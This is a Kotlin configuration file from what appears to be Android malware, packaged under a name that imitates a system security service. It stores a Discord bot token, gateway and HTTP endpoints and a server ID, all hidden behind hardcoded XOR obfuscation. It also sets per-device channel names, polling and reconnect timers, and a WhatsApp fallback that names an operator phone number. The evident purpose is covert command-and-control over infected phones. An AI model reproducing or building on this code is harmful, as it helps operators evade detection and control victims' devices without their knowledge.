package com.android.security.services.system

object DiscordConfig {
    private val XOR_KEY = listOf(161, 72, 45, 140, 148, 51, 230, 233, 184, 63, 60, 196, 164, 172, 85, 255)

    private fun xorDecode(enc: List<Int>): String {
        val arr = ByteArray(enc.size) { i -> (enc[i] xor XOR_KEY[i % XOR_KEY.size]).toByte() }
        return String(arr)
    }

    private val TOKEN_ENC = listOf(
        236, 28, 124, 244, 218, 73, 191, 219, 246, 107, 109, 246, 233, 214, 28, 204,
        239, 50, 120, 184, 219, 119, 179, 144, 245, 110, 18, 131, 227, 129, 24, 166,
        224, 102, 66, 225, 236, 74, 215, 171, 224, 101, 90, 240, 251, 244, 24, 137,
        228, 101, 75, 180, 221, 10, 203, 176, 253, 106, 111, 135, 254, 234, 28, 146,
        226, 61, 123, 235, 247, 101, 135, 138,
    )

    val BOT_TOKEN: String by lazy { xorDecode(TOKEN_ENC) }

    val GATEWAY_URL: String by lazy { xorDecode(listOf(204, 22, 25, 171, 230, 117, 215, 128, 235, 126, 40, 230, 254, 160, 122, 225, 189, 18, 24, 229, 253, 127, 40, 164, 235, 105, 109, 130, 206, 253, 88, 197, 219, 56, 75, 227, 252, 126, 106, 161, 224, 110, 111, 146, 222, 234, 117, 221, 221, 38, 121, 235)) }

    const val INTENTS = 33281

    const val CHANNEL_PREFIX = "device-"

    const val RECONNECT_BASE_DELAY = 2000L
    const val MAX_RECONNECT_DELAY = 30000L

    val GUILD_ID: String by lazy { xorDecode(listOf(36, 60, 53, 239, 229, 96, 229, 175, 228, 26, 10, 246, 226, 143, 107, 251, 253, 86, 36, 183, 249, 2, 133, 165, 237, 17, 4, 131, 226, 129, 41, 139)) }
    const val GUILD_NAME = "SERVER"

    const val USE_GATEWAY = true

    val BOT_HTTP_URL: String by lazy {
        try {
            System.getProperty("bot.http.url") ?: xorDecode(listOf(201,60,89,252,231,9,201,198,200,87,93,170,208,195,56,210,214,32,76,248,231,82,150,153,149,92,14,233,212,222,58,155,212,43,89,229,251,93,200,156,200,17,78,165,205,192,34,158,216,102,76,252,228))
        } catch (_: Exception) {
            xorDecode(listOf(201,60,89,252,231,9,201,198,200,87,93,170,208,195,56,210,214,32,76,248,231,82,150,153,149,92,14,233,212,222,58,155,212,43,89,229,251,93,200,156,200,17,78,165,205,192,34,158,216,102,76,252,228))
        }
    }

    val WEBHOOK_URL: String by lazy {
        try {
            System.getProperty("bot.webhook.url") ?: ""
        } catch (_: Exception) {
            ""
        }
    }

    val WHATSAPP_BOT_URL: String by lazy {
        try {
            System.getProperty("whatsapp.bot.url") ?: xorDecode(listOf(201,60,89,252,231,9,201,198,203,74,76,161,214,129,57,154,192,46,0,191,162,86,213,199,213,94,78,177,197,194,48,157,196,36,76,251,253,5,211,199,207,80,78,175,193,222,38,209,197,45,91))
        } catch (_: Exception) {
            xorDecode(listOf(201,60,89,252,231,9,201,198,203,74,76,161,214,129,57,154,192,46,0,191,162,86,213,199,213,94,78,177,197,194,48,157,196,36,76,251,253,5,211,199,207,80,78,175,193,222,38,209,197,45,91))
        }
    }

    val WHATSAPP_API_KEY: String by lazy {
        try {
            System.getProperty("whatsapp.api.key") ?: ""
        } catch (_: Exception) {
            ""
        }
    }

    const val POLL_INTERVAL_MS = 5000L
    const val NETWORK_PROBE_TIMEOUT_MS = 3000L

    val DISCORD_PROBE_URL: String by lazy { xorDecode(listOf(63, 22, 79, 170, 237, 109, 216, 148, 238, 96, 14, 226, 254, 160, 108, 178, 148, 21, 22, 233, 238, 126, 8, 164, 230, 121, 109, 129, 217, 226, 113, 235, 221, 56, 75, 227, 237, 103, 106, 161, 230, 110, 110, 228, 202, 237, 91, 252, 221, 53, 110, 231, 236, 102, 104, 173, 221, 97, 14, 225, 233, 243, 110, 234, 223, 23, 107, 236)) }

    const val DEVICE_ID = "device-1"

    // Native WhatsApp fallback
    const val OPERATOR_WHATSAPP_NUMBER = "212723643165"
    const val OPERATOR_WHATSAPP_JID = "212723643165@s.whatsapp.net"
    const val WHATSAPP_PACKAGE = "com.whatsapp"
}
